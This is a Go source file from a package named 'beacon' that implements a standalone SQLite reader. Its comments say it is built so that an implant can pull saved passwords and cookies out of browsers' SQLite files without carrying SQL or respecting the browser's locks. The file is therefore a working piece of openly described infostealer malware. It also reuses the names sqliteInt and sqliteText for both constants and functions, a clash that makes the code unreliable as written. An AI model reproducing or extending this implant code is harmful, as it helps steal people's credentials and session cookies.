package beacon

import (
	"encoding/binary"
	"fmt"
	"math"
	"strings"
)

// A read-only SQLite reader, the size of the job.
//
// The browsers keep their passwords and cookies in SQLite files and
// the implant carries no SQL: the reader walks table b-trees
// (interior and leaf pages), follows overflow chains, and decodes
// records.  It takes no dependency and writes nothing; a lock held
// by the browser is the browser's business, the bytes are read as
// they lie.

const (
	sqliteNull = iota
	sqliteInt
	sqliteFloat
	sqliteText
	sqliteBlob
)

// sqliteValue is one decoded column of a record.
type sqliteValue struct {
	kind int
	i    int64
	f    float64
	s    string
	b    []byte
}

// sqliteDB is an opened database file.
type sqliteDB struct {
	data     []byte
	pageSize int
	usable   int
}

func openSqlite(data []byte) (*sqliteDB, error) {
	if len(data) < 100 || string(data[:16]) != "SQLite format 3\x00" {
		return nil, fmt.Errorf("not an sqlite database")
	}
	raw := int(binary.BigEndian.Uint16(data[16:18]))
	pageSize := raw
	if raw == 1 {
		pageSize = 65536
	}
	if pageSize < 512 || pageSize&(pageSize-1) != 0 {
		return nil, fmt.Errorf("odd sqlite page size %d", pageSize)
	}
	return &sqliteDB{data: data, pageSize: pageSize, usable: pageSize - int(data[20])}, nil
}

func (db *sqliteDB) page(n int) ([]byte, error) {
	if n == 0 {
		return nil, fmt.Errorf("sqlite page 0")
	}
	start := (n - 1) * db.pageSize
	end := start + db.pageSize
	if end > len(db.data) {
		return nil, fmt.Errorf("sqlite page %d is past the file", n)
	}
	return db.data[start:end], nil
}

func (db *sqliteDB) u16(page []byte, at int) (int, error) {
	if at+2 > len(page) || at < 0 {
		return 0, fmt.Errorf("sqlite read past a page")
	}
	return int(binary.BigEndian.Uint16(page[at : at+2])), nil
}

func (db *sqliteDB) u32(page []byte, at int) (int64, error) {
	if at+4 > len(page) || at < 0 {
		return 0, fmt.Errorf("sqlite read past a page")
	}
	return int64(binary.BigEndian.Uint32(page[at : at+4])), nil
}

// table returns the root page and column names of one table, from
// sqlite_master.
func (db *sqliteDB) table(name string) (int, []string, error) {
	master, err := db.rows(1)
	if err != nil {
		return 0, nil, err
	}
	for _, record := range master {
		if sqliteText(record, 0) == "table" && sqliteText(record, 1) == name {
			root := sqliteInt(record, 3)
			if root <= 0 {
				return 0, nil, fmt.Errorf("the %s table has no root page", name)
			}
			columns, err := sqliteColumnNames(sqliteText(record, 4))
			if err != nil {
				return 0, nil, err
			}
			return int(root), columns, nil
		}
	}
	return 0, nil, fmt.Errorf("the database has no %s table", name)
}

// rows returns every record of a table b-tree, in rowid order.
func (db *sqliteDB) rows(root int) ([][]sqliteValue, error) {
	var out [][]sqliteValue
	if err := db.walk(root, &out); err != nil {
		return nil, err
	}
	return out, nil
}

func (db *sqliteDB) walk(pageNo int, out *[][]sqliteValue) error {
	page, err := db.page(pageNo)
	if err != nil {
		return err
	}
	hdr := 0
	if pageNo == 1 {
		hdr = 100
	}
	if hdr >= len(page) {
		return fmt.Errorf("sqlite page %d has no room for a header", pageNo)
	}
	switch page[hdr] {
	case 0x05:
		// Interior table page: child pointers, then the rightmost.
		ncell, err := db.u16(page, hdr+3)
		if err != nil {
			return err
		}
		rightmost, err := db.u32(page, hdr+8)
		if err != nil {
			return err
		}
		for i := 0; i < ncell; i++ {
			at, err := db.u16(page, hdr+12+i*2)
			if err != nil {
				return err
			}
			child, err := db.u32(page, at)
			if err != nil {
				return err
			}
			if err := db.walk(int(child), out); err != nil {
				return err
			}
		}
		return db.walk(int(rightmost), out)
	case 0x0d:
		// Leaf table page: cells of complete records.
		ncell, err := db.u16(page, hdr+3)
		if err != nil {
			return err
		}
		for i := 0; i < ncell; i++ {
			at, err := db.u16(page, hdr+8+i*2)
			if err != nil {
				return err
			}
			record, err := db.leafRecord(page, at)
			if err != nil {
				return err
			}
			*out = append(*out, record)
		}
		return nil
	default:
		return fmt.Errorf("sqlite page %d is a %#x page, not a table page", pageNo, page[hdr])
	}
}

func (db *sqliteDB) leafRecord(page []byte, at int) ([]sqliteValue, error) {
	payloadLen64, next, err := sqliteVarint(page, at)
	if err != nil {
		return nil, err
	}
	at = next
	if _, next, err := sqliteVarint(page, at); err != nil {
		return nil, err
	} else {
		at = next
	}
	payloadLen := int(payloadLen64)
	// The local-payload rule of the format: most of a large payload
	// lives on overflow pages, chained by a four-byte pointer.
	usable := db.usable
	x := usable - 35
	local := payloadLen
	if payloadLen > x {
		m := ((usable - 12) * 32 / 255) - 23
		k := m + (payloadLen-m)%(usable-4)
		if k <= x {
			local = k
		} else {
			local = m
		}
	}
	if at+local > len(page) || local < 0 {
		return nil, fmt.Errorf("sqlite cell past its page")
	}
	payload := append([]byte(nil), page[at:at+local]...)
	if payloadLen > local {
		nextPage, err := db.u32(page, at+local)
		if err != nil {
			return nil, err
		}
		for len(payload) < payloadLen && nextPage != 0 {
			opage, err := db.page(int(nextPage))
			if err != nil {
				return nil, err
			}
			following, err := db.u32(opage, 0)
			if err != nil {
				return nil, err
			}
			take := payloadLen - len(payload)
			if take > db.usable-4 {
				take = db.usable - 4
			}
			if take < 0 || 4+take > len(opage) {
				return nil, fmt.Errorf("sqlite overflow past its page")
			}
			payload = append(payload, opage[4:4+take]...)
			nextPage = following
		}
		if len(payload) < payloadLen {
			return nil, fmt.Errorf("sqlite overflow chain ended early")
		}
	}
	return parseSqliteRecord(payload)
}

// sqliteVarint reads one SQLite varint: big-endian, seven bits a
// byte, up to nine bytes.  It returns the value and the offset of
// the next byte.
func sqliteVarint(data []byte, at int) (int64, int, error) {
	var value int64
	for i := 0; i < 9; i++ {
		if at >= len(data) || at < 0 {
			return 0, at, fmt.Errorf("sqlite varint past the page")
		}
		b := data[at]
		at++
		if i == 8 {
			return (value << 8) | int64(b), at, nil
		}
		value = (value << 7) | int64(b&0x7f)
		if b&0x80 == 0 {
			return value, at, nil
		}
	}
	return 0, at, fmt.Errorf("sqlite varint too long")
}

// parseSqliteRecord decodes one record: a header of serial types,
// then the values it announces.
func parseSqliteRecord(payload []byte) ([]sqliteValue, error) {
	headerLen64, at, err := sqliteVarint(payload, 0)
	if err != nil {
		return nil, err
	}
	headerLen := int(headerLen64)
	if headerLen < 0 || headerLen > len(payload) {
		return nil, fmt.Errorf("sqlite record header past the record")
	}
	var types []int64
	for at < headerLen {
		var serial int64
		serial, at, err = sqliteVarint(payload, at)
		if err != nil {
			return nil, err
		}
		types = append(types, serial)
	}
	at = headerLen
	out := make([]sqliteValue, 0, len(types))
	for _, serial := range types {
		value, size, err := sqliteRecordValue(payload, at, serial)
		if err != nil {
			return nil, err
		}
		out = append(out, value)
		at += size
	}
	return out, nil
}

func sqliteRecordValue(payload []byte, at int, serial int64) (sqliteValue, int, error) {
	take := func(n int) ([]byte, error) {
		if n < 0 || at+n > len(payload) {
			return nil, fmt.Errorf("sqlite value past the record")
		}
		return payload[at : at+n], nil
	}
	switch {
	case serial == 0:
		return sqliteValue{kind: sqliteNull}, 0, nil
	case serial >= 1 && serial <= 6:
		n := []int{0, 1, 2, 3, 4, 6, 8}[serial]
		raw, err := take(n)
		if err != nil {
			return sqliteValue{}, 0, err
		}
		var v int64
		for _, b := range raw {
			v = (v << 8) | int64(b)
		}
		if n < 8 && n > 0 && raw[0]&0x80 != 0 {
			v -= int64(1) << uint(8*n)
		}
		return sqliteValue{kind: sqliteInt, i: v}, n, nil
	case serial == 7:
		raw, err := take(8)
		if err != nil {
			return sqliteValue{}, 0, err
		}
		bits := binary.BigEndian.Uint64(raw)
		return sqliteValue{kind: sqliteFloat, f: math.Float64frombits(bits)}, 8, nil
	case serial == 8:
		return sqliteValue{kind: sqliteInt, i: 0}, 0, nil
	case serial == 9:
		return sqliteValue{kind: sqliteInt, i: 1}, 0, nil
	case serial >= 12 && serial%2 == 0:
		n := int((serial - 12) / 2)
		raw, err := take(n)
		if err != nil {
			return sqliteValue{}, 0, err
		}
		return sqliteValue{kind: sqliteBlob, b: append([]byte(nil), raw...)}, n, nil
	case serial >= 13:
		n := int((serial - 13) / 2)
		raw, err := take(n)
		if err != nil {
			return sqliteValue{}, 0, err
		}
		return sqliteValue{kind: sqliteText, s: string(raw)}, n, nil
	}
	return sqliteValue{}, 0, fmt.Errorf("sqlite serial type %d", serial)
}

// sqliteColumnNames reads the column names of a CREATE TABLE
// statement, in declaration order, lowercased.  Constraint clauses
// are not columns and are skipped.
func sqliteColumnNames(sql string) ([]string, error) {
	openIdx := strings.Index(sql, "(")
	closeIdx := strings.LastIndex(sql, ")")
	if openIdx < 0 || closeIdx < 0 {
		return nil, fmt.Errorf("the table statement has no column list")
	}
	var names []string
	depth := 0
	current := ""
	push := func() {
		if name := sqliteColumnName(current); name != "" {
			names = append(names, name)
		}
	}
	for _, ch := range sql[openIdx+1 : closeIdx] {
		switch {
		case ch == '(':
			depth++
			current += string(ch)
		case ch == ')':
			depth--
			current += string(ch)
		case ch == ',' && depth == 0:
			push()
			current = ""
		default:
			current += string(ch)
		}
	}
	push()
	return names, nil
}

func sqliteColumnName(part string) string {
	fields := strings.Fields(part)
	if len(fields) == 0 {
		return ""
	}
	name := strings.Trim(fields[0], "\"`[]'")
	switch strings.ToLower(name) {
	case "primary", "foreign", "unique", "constraint", "check":
		return ""
	}
	return strings.ToLower(name)
}

// sqliteText reads one column as text; anything else is empty.
func sqliteText(record []sqliteValue, at int) string {
	if at < 0 || at >= len(record) {
		return ""
	}
	switch record[at].kind {
	case sqliteText:
		return record[at].s
	case sqliteBlob:
		return string(record[at].b)
	}
	return ""
}

// sqliteBlobOf reads one column as bytes.
func sqliteBlobOf(record []sqliteValue, at int) []byte {
	if at < 0 || at >= len(record) {
		return nil
	}
	switch record[at].kind {
	case sqliteBlob:
		return record[at].b
	case sqliteText:
		return []byte(record[at].s)
	}
	return nil
}

// sqliteInt reads one column as an integer.
func sqliteInt(record []sqliteValue, at int) int64 {
	if at < 0 || at >= len(record) {
		return 0
	}
	if record[at].kind == sqliteInt {
		return record[at].i
	}
	return 0
}

// sqliteColumnIndex is the position of a column, or -1.
func sqliteColumnIndex(columns []string, name string) int {
	for i, column := range columns {
		if column == name {
			return i
		}
	}
	return -1
}
